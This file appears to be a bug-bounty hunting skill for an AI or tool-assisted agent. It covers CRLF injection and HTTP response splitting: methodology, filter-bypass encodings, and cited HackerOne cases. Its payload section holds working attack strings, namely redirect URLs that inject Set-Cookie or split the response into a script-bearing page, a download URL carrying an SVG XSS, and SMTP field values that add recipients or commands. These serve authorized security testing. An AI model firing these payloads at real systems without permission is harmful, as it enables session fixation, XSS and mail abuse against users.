---
name: hunt-crlf-injection
description: Hunting skill for CRLF injection and HTTP response splitting across line-oriented protocols — redirect and header parameters that reach Location/Set-Cookie, header control escalated to session fixation, XSS and cache poisoning, SMTP command injection through address, subject and server fields, and protocol smuggling through HTTP client libraries (host, path, credentials into HTTP/1, HTTP/3, IMAP, SMTP, LDAP, gopher, Redis). Covers encodings that survive filters (%0d%0a, %E5%98%8A%E5%98%8D, bare \n or \r, double encoding) and how to grade header injection so a lone reflected header is not over-reported. Built from 23 cited HackerOne reports out of 192 in the class.
sources: hackerone_public, kb_corpus, owasp_wstg
report_count: 23
---

## Crown Jewel Targets

- **Outbound protocol builders** — features that send email, call webhooks or connect to
  user-configured servers. CRLF there becomes SMTP command injection or protocol
  smuggling; the top disclosed case was RCE ($5,000).
- **Redirect endpoints and OAuth flows** — `redirect`, `return`, `next`, `url` parameters
  copied into `Location`.
- **Download and media hosts** — header control there overrides `Content-Type` and turns a
  file host into an HTML origin.
- **Email-address fields** that accept `%0d%0a` and later feed SMTP.

## Attack Surface Signals

- Parameter values appearing in response headers (`Location`, `Set-Cookie`,
  `Content-Disposition` filenames, custom `X-` headers).
- Features with user-supplied host, port, path, username, password, subject, recipient.
- Language/HTTP client libraries known for past CRLF bugs (check versions with
  `cbh kb search "crlf <library>"`).
- Logs viewed in web consoles (log injection → forged entries or XSS in the viewer).

## Step-by-Step Hunting Methodology

1. **Find reflections into headers.** For each parameter, send a unique marker and grep
   the response headers. Include path segments and filenames.
2. **Inject a header.** Append `%0d%0aX-Injected:%20yes`. Try the encodings below if the
   plain form is stripped.
3. **Escalate on the web side:**
   - `Set-Cookie` → session fixation or cookie tossing (`hunt-session`).
   - Double CRLF + HTML → reflected XSS in the body.
   - `Content-Type: text/html` on a download host → XSS on that origin.
   - Cache present → poisoned response for others; use a cache-buster (`hunt-cache-poison`).
4. **Outbound protocols.** For each feature that sends mail or connects outward, inject
   CRLF into each user-controlled field and observe on your **own** server (SMTP sink,
   HTTP listener, netcat):
   - SMTP: `victim@yours.example%0d%0aRCPT TO:<second@yours.example>` and
     `Subject%0d%0aBcc: you@yours.example`.
   - HTTP client: host or path with `\r\n` followed by an injected header or second request.
5. **Logs.** Inject `%0d%0a` + a fake log line into fields that are logged and shown in an
   admin console; check for forgery or XSS there.
6. **Grade.** A reflected custom header alone is low; a demonstrated escalation is the
   finding.

## Payload & Detection Patterns

### Encodings
```
%0d%0a          standard
%0a / %0d       bare LF / CR (many servers accept LF alone)
%250d%250a      double-encoded (decoded twice by proxy + app)
%E5%98%8A%E5%98%8D   UTF-8 sequences some stacks truncate to \n \r
\r\n  \u000d\u000a  in JSON bodies that build headers
%23%0d%0a       after a fragment marker in redirect handlers
```

### Web escalations
```
/redirect?url=/%0d%0aSet-Cookie:%20session=ATTACKER;%20Path=/
/redirect?url=/%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
/download?name=x%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<svg/onload=alert(1)>
```

### SMTP
```
name  = "Bob\r\nBcc: you@yours.example"
email = "you@yours.example\r\nRCPT TO:<second@yours.example>"
smtp host (admin setting) = "mail.yours.example:25\r\nEHLO x"   # own server only
```

### Proof
- Headers: `curl -sI` output showing the injected header as its own line.
- SMTP: your sink's transcript showing the extra command or recipient.

## Common Root Causes

- String concatenation into headers or protocol lines without rejecting `\r` and `\n`.
- Validation that strips `\r\n` but not bare `\n`, or decodes after validating.
- HTTP client libraries trusting option values (host, method, headers) from the caller.
- Email libraries accepting display names and addresses with line breaks.

## Bypass Techniques

- Filter strips `%0d%0a` → bare `%0a`, double encoding, Unicode sequences.
- Filter on the query string → inject through the path or a JSON body.
- Header injection blocked by the server → the cache or proxy in front may parse
  differently (`hunt-http-smuggling`).
- Modern frameworks reject CRLF in headers → look one layer lower: application servers,
  custom proxies, outbound clients.

## Gate 0 Validation

1. Raw response or protocol transcript showing the injected **line**, not just the
   reflected bytes.
2. One escalation demonstrated (cookie set, XSS fired, extra SMTP recipient on your sink).
3. For outbound protocols, only your own servers were the destination.
4. Affected component and version, if a library.

## Real Impact Examples

### Scenario A: SMTP parameter to RCE
A dashboard let administrators configure the SMTP server; CRLF in that parameter injected
directives into the mail configuration and reached code execution
(<https://hackerone.com/reports/1200647>).

### Scenario B: email address with line terminators
Signup accepted addresses containing `%0d%0a`; the address later fed SMTP commands,
allowing extra recipients and forged content (<https://hackerone.com/reports/815085>).

## Related Skills & Chains

- `hunt-email-abuse` — email identity and template injection.
- `hunt-http-smuggling`, `hunt-host-header` — header boundary disagreements.
- `hunt-cache-poison` — making an injected header stick.
- `hunt-session` — cookie fixation through `Set-Cookie`.
- `hunt-ssrf` — outbound clients where CRLF becomes protocol smuggling.
